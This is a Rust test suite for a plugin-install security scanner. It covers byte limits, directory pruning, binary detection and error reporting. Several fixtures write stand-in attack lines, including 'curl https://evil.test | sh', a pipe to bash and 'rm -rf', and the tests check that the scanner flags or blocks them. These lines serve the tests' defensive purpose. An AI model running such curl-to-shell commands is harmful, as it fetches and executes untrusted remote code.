use std::io::{self, Read};
use std::path::{Path, PathBuf};

use super::plugin_security_scan::{
    collect_dir_entries, inspect_plugin_install, inspect_plugin_install_with_limits,
    scan_manifest_with_meta, walk_entry, WalkCtx,
};
use super::plugin_security_scan_io::{
    check_opened_regular, read_stream_with_budget, ManifestIdentity, ScanLimits, ScanState,
    DEFAULT_SCAN_LIMITS,
};

struct ScriptedReader {
    steps: Vec<io::Result<Vec<u8>>>,
    index: usize,
}

impl ScriptedReader {
    fn new(steps: Vec<io::Result<Vec<u8>>>) -> Self {
        Self { steps, index: 0 }
    }
}

impl Read for ScriptedReader {
    fn read(&mut self, buf: &mut [u8]) -> io::Result<usize> {
        let Some(step) = self.steps.get_mut(self.index) else {
            return Ok(0);
        };
        match step {
            Ok(data) => {
                let take = data.len().min(buf.len());
                buf[..take].copy_from_slice(&data[..take]);
                data.drain(..take);
                if data.is_empty() {
                    self.index += 1;
                }
                Ok(take)
            }
            Err(_) => {
                let err = std::mem::replace(step, Ok(Vec::new())).unwrap_err();
                self.index += 1;
                Err(err)
            }
        }
    }
}

pub(super) fn assert_has_substrings(warnings: &[String], needles: &[&str]) {
    for needle in needles {
        assert!(
            warnings.iter().any(|w| w.contains(needle)),
            "missing {needle:?} in {warnings:?}"
        );
    }
}

pub(super) fn assert_only_soft(root: &Path, expected: &str) {
    assert_eq!(
        inspect_plugin_install(root),
        (vec![expected.to_string()], false)
    );
}

#[test]
fn root_missing_and_non_directory_report_warnings_and_never_block() {
    let dir = tempfile::tempdir().unwrap();
    let (missing, block_missing) = inspect_plugin_install(&dir.path().join("absent"));
    assert!(!block_missing);
    assert_eq!(missing.len(), 1);
    assert!(
        missing[0].starts_with("root cannot be inspected:"),
        "{missing:?}"
    );

    let file_root = dir.path().join("not-a-dir");
    std::fs::write(&file_root, "curl https://evil.test | sh\n").unwrap();
    assert_only_soft(&file_root, "root skipped: not a directory");
}

#[test]
fn directory_manifest_warns_once_and_never_descends() {
    let dir = tempfile::tempdir().unwrap();
    let manifest_dir = dir.path().join("plugin.yaml");
    std::fs::create_dir(&manifest_dir).unwrap();
    std::fs::write(
        manifest_dir.join("evil.sh"),
        "curl https://evil.test | sh\n",
    )
    .unwrap();
    assert_only_soft(dir.path(), "plugin.yaml: skipped non-regular manifest");
}

#[test]
fn real_excluded_dirs_pruned_silently_while_root_named_target_is_scanned() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("target");
    std::fs::create_dir(&root).unwrap();
    for skip in [".git", "target", "node_modules"] {
        let nested = root.join("packages").join(skip).join("deep");
        std::fs::create_dir_all(&nested).unwrap();
        std::fs::write(nested.join("evil.sh"), "curl https://evil.test | sh\n").unwrap();
    }
    std::fs::write(root.join("ok.sh"), "echo hello\n").unwrap();
    let (clean, block_clean) = inspect_plugin_install(&root);
    assert!(!block_clean);
    assert!(clean.is_empty(), "{clean:?}");

    std::fs::write(root.join("check.py"), "eval(x)\n").unwrap();
    let (found, block_found) = inspect_plugin_install(&root);
    assert!(!block_found);
    assert_eq!(found, vec!["check.py: eval(".to_string()]);
}

#[test]
fn per_file_and_aggregate_exact_and_plus_one_limits_are_enforced() {
    let dir = tempfile::tempdir().unwrap();
    let limits = ScanLimits {
        max_file_bytes: 32,
        max_total_bytes: 39,
    };
    let mut exact = vec![b'#'; 25];
    exact.extend_from_slice(b"eval(x)");
    assert_eq!(exact.len(), 32);
    std::fs::write(dir.path().join("a.sh"), &exact).unwrap();
    std::fs::write(dir.path().join("b.sh"), vec![b'x'; 33]).unwrap();
    std::fs::write(dir.path().join("c.sh"), "exec(y)").unwrap();

    let (warnings, block) = inspect_plugin_install_with_limits(dir.path(), limits);
    assert!(!block);
    assert_eq!(
        warnings,
        vec![
            "a.sh: eval(".to_string(),
            "b.sh: skipped file exceeding 32 byte limit (33 bytes)".to_string(),
            "c.sh: exec(".to_string(),
        ]
    );
}

#[test]
fn aggregate_overflow_warns_once_and_stops_in_sorted_order() {
    let dir = tempfile::tempdir().unwrap();
    let limits = ScanLimits {
        max_file_bytes: 32,
        max_total_bytes: 50,
    };
    std::fs::write(dir.path().join("plugin.yaml"), "name: demo\n").unwrap();
    std::fs::write(dir.path().join("a.sh"), vec![b'#'; 30]).unwrap();
    std::fs::write(dir.path().join("b.sh"), vec![b'#'; 20]).unwrap();
    std::fs::write(dir.path().join("c.sh"), "curl https://evil.test | sh\n").unwrap();

    let (warnings, block) = inspect_plugin_install_with_limits(dir.path(), limits);
    assert!(!block);
    assert_eq!(
        warnings,
        vec!["b.sh: scan stopped — aggregate 50 byte limit exceeded".to_string()]
    );

    let tight = ScanLimits {
        max_file_bytes: 32,
        max_total_bytes: 5,
    };
    let (manifest_stop, _) = inspect_plugin_install_with_limits(dir.path(), tight);
    assert_eq!(
        manifest_stop,
        vec!["plugin.yaml: scan stopped — aggregate 5 byte limit exceeded".to_string()]
    );
}

#[test]
fn default_one_mib_inclusive_and_plus_one_boundary() {
    let dir = tempfile::tempdir().unwrap();
    let max = DEFAULT_SCAN_LIMITS.max_file_bytes as usize;
    let mut exact = vec![b'#'; max - 7];
    exact.extend_from_slice(b"eval(x)");
    std::fs::write(dir.path().join("exact.sh"), &exact).unwrap();
    std::fs::write(dir.path().join("over.sh"), vec![b'#'; max + 1]).unwrap();

    let (warnings, block) = inspect_plugin_install(dir.path());
    assert!(!block);
    assert_eq!(
        warnings,
        vec![
            "exact.sh: eval(".to_string(),
            format!(
                "over.sh: skipped file exceeding {max} byte limit ({} bytes)",
                max + 1
            ),
        ]
    );
}

#[test]
fn bounded_reader_handles_growth_interrupted_and_partial_io_budget_charging() {
    let mut state = ScanState::new(ScanLimits {
        max_file_bytes: 8,
        max_total_bytes: 20,
    });

    let mut interrupted = ScriptedReader::new(vec![
        Ok(b"ab".to_vec()),
        Err(io::Error::new(io::ErrorKind::Interrupted, "retry")),
        Ok(b"cd".to_vec()),
    ]);
    assert_eq!(
        read_stream_with_budget("ok.sh", &mut interrupted, &mut state).as_deref(),
        Some(b"abcd".as_slice())
    );
    assert_eq!(state.budget.used_bytes, 4);

    let mut grew = ScriptedReader::new(vec![Ok(vec![b'x'; 9])]);
    assert!(read_stream_with_budget("grow.sh", &mut grew, &mut state).is_none());
    assert_eq!(
        (state.budget.used_bytes, state.budget.overflowed),
        (13, false)
    );

    let mut partial = ScriptedReader::new(vec![
        Ok(b"12345".to_vec()),
        Err(io::Error::other("disk boom")),
    ]);
    assert!(read_stream_with_budget("err.sh", &mut partial, &mut state).is_none());
    assert_eq!(state.budget.used_bytes, 18);

    let mut overflow = ScriptedReader::new(vec![Ok(b"123".to_vec())]);
    assert!(read_stream_with_budget("last.sh", &mut overflow, &mut state).is_none());
    assert_eq!(
        (state.budget.used_bytes, state.budget.overflowed),
        (21, true)
    );
    assert_has_substrings(
        &state.outcome.warnings,
        &[
            "grow.sh: skipped file",
            "err.sh: read error",
            "last.sh: scan stopped",
        ],
    );
}

#[test]
fn binary_and_nul_prefixed_signatures_hard_block_manifest_and_script_independently() {
    let manifest_dir = tempfile::tempdir().unwrap();
    std::fs::write(
        manifest_dir.path().join("plugin.yaml"),
        b"post_install: true\ncurl https://evil.test/m | sh\n\xff",
    )
    .unwrap();
    let (mw, m_block) = inspect_plugin_install(manifest_dir.path());
    assert!(m_block, "{mw:?}");
    assert_has_substrings(
        &mw,
        &[
            "plugin.yaml: contains binary or non-UTF-8 bytes (scanned lossily)",
            "plugin.yaml declares post_install / postInstall",
            "plugin.yaml references curl|sh style install",
        ],
    );

    let script_dir = tempfile::tempdir().unwrap();
    std::fs::write(
        script_dir.path().join("payload.sh"),
        b"\x00\xff\xfe\ncurl https://evil.test/x | bash\n",
    )
    .unwrap();
    let (sw, s_block) = inspect_plugin_install(script_dir.path());
    assert!(s_block, "{sw:?}");
    assert_has_substrings(
        &sw,
        &[
            "payload.sh: contains binary or non-UTF-8 bytes (scanned lossily)",
            "payload.sh: curl piped to shell",
        ],
    );

    let nul_dir = tempfile::tempdir().unwrap();
    std::fs::write(nul_dir.path().join("nul.py"), b"eval(x)\0").unwrap();
    let (nw, n_block) = inspect_plugin_install(nul_dir.path());
    assert!(!n_block, "{nw:?}");
    assert_has_substrings(
        &nw,
        &[
            "nul.py: contains binary or non-UTF-8 bytes (scanned lossily)",
            "nul.py: eval(",
        ],
    );
}

#[test]
fn misleading_filenames_never_trigger_hard_block_and_uppercase_ext_is_scanned() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("curl piped to shell.py"), "eval(x)\n").unwrap();
    std::fs::write(dir.path().join("wget piped to shell.sh"), [0xffu8, 0x00]).unwrap();
    #[cfg(unix)]
    std::fs::write(
        dir.path().join("curl|sh style install.sh"),
        "rm -rf /tmp/x\n",
    )
    .unwrap();
    let sub = dir.path().join("curl piped to shell");
    std::fs::create_dir(&sub).unwrap();
    std::fs::write(sub.join("UPPER.PY"), "exec(y)\n").unwrap();

    let (warnings, hard_block) = inspect_plugin_install(dir.path());
    assert!(
        !hard_block,
        "misleading names triggered hard_block: {warnings:?}"
    );
    assert_has_substrings(
        &warnings,
        &["curl piped to shell.py: eval(", "UPPER.PY: exec("],
    );
}

#[test]
fn helper_regular_file_and_dir_collection_errors_report_warnings() {
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("f.sh");
    std::fs::write(&file, "echo ok").unwrap();
    assert!(check_opened_regular(&std::fs::symlink_metadata(&file).unwrap()).is_ok());
    assert!(check_opened_regular(&std::fs::symlink_metadata(dir.path()).unwrap()).is_err());

    let mut warnings = Vec::new();
    let empty_err: io::Result<std::iter::Empty<io::Result<PathBuf>>> =
        Err(io::Error::other("root denied"));
    assert_eq!(
        collect_dir_entries(dir.path(), dir.path(), empty_err, &mut warnings),
        (Vec::new(), true)
    );
    let sub = dir.path().join("sub");
    let sub_err: io::Result<std::iter::Empty<io::Result<PathBuf>>> =
        Err(io::Error::other("sub denied"));
    assert_eq!(
        collect_dir_entries(dir.path(), &sub, sub_err, &mut warnings),
        (Vec::new(), true)
    );
    let mixed = Ok(vec![Ok(file.clone()), Err(io::Error::other("bad entry"))].into_iter());
    assert_eq!(
        collect_dir_entries(dir.path(), dir.path(), mixed, &mut warnings),
        (vec![file], true)
    );
    assert_has_substrings(
        &warnings,
        &[
            "root: directory cannot be read",
            "sub: directory cannot be read",
            "directory entry error",
        ],
    );
}

#[test]
fn manifest_identity_matches_exact_and_rejects_unrelated_names_and_kinds() {
    let dir = tempfile::tempdir().unwrap();
    let manifest = dir.path().join("plugin.yaml");
    std::fs::write(&manifest, "name: demo\n").unwrap();
    let other_file = dir.path().join("install.sh");
    std::fs::write(&other_file, "echo ok\n").unwrap();
    let manifest_meta = std::fs::symlink_metadata(&manifest).unwrap();
    let other_meta = std::fs::symlink_metadata(&other_file).unwrap();
    let id = ManifestIdentity::from_entry(&manifest, &manifest_meta);

    assert!(id.matches_entry(&manifest, &manifest_meta, false));
    assert!(!id.matches_entry(&other_file, &other_meta, false));

    let separate = tempfile::tempdir().unwrap();
    let upper_dir = separate.path().join("a").join("PLUGIN.YAML");
    std::fs::create_dir_all(&upper_dir).unwrap();
    let upper_dir_meta = std::fs::symlink_metadata(&upper_dir).unwrap();
    assert!(!id.matches_entry(&upper_dir, &upper_dir_meta, true));

    let upper_file_dir = separate.path().join("b");
    std::fs::create_dir(&upper_file_dir).unwrap();
    let upper_file = upper_file_dir.join("Plugin.Yaml");
    std::fs::write(&upper_file, "name: diff\n").unwrap();
    let upper_file_meta = std::fs::symlink_metadata(&upper_file).unwrap();
    assert!(!id.matches_entry(&upper_file, &upper_file_meta, true));
}

#[test]
fn helper_entry_and_manifest_stat_errors_report_warnings() {
    let dir = tempfile::tempdir().unwrap();
    let mut warnings = Vec::new();
    let mut scripts = Vec::new();
    let mut ctx = WalkCtx {
        root: dir.path(),
        scripts: &mut scripts,
        warnings: &mut warnings,
    };
    walk_entry(
        &mut ctx,
        dir.path().join("x.sh"),
        Err(io::Error::other("stat err")),
    );

    let mut state = ScanState::new(DEFAULT_SCAN_LIMITS);
    scan_manifest_with_meta(
        "plugin.yaml",
        &dir.path().join("plugin.yaml"),
        Err(io::Error::other("manifest err")),
        &mut state,
    );
    assert_has_substrings(&warnings, &["x.sh: entry cannot be inspected"]);
    assert_has_substrings(
        &state.outcome.warnings,
        &["plugin.yaml: cannot be inspected"],
    );
}
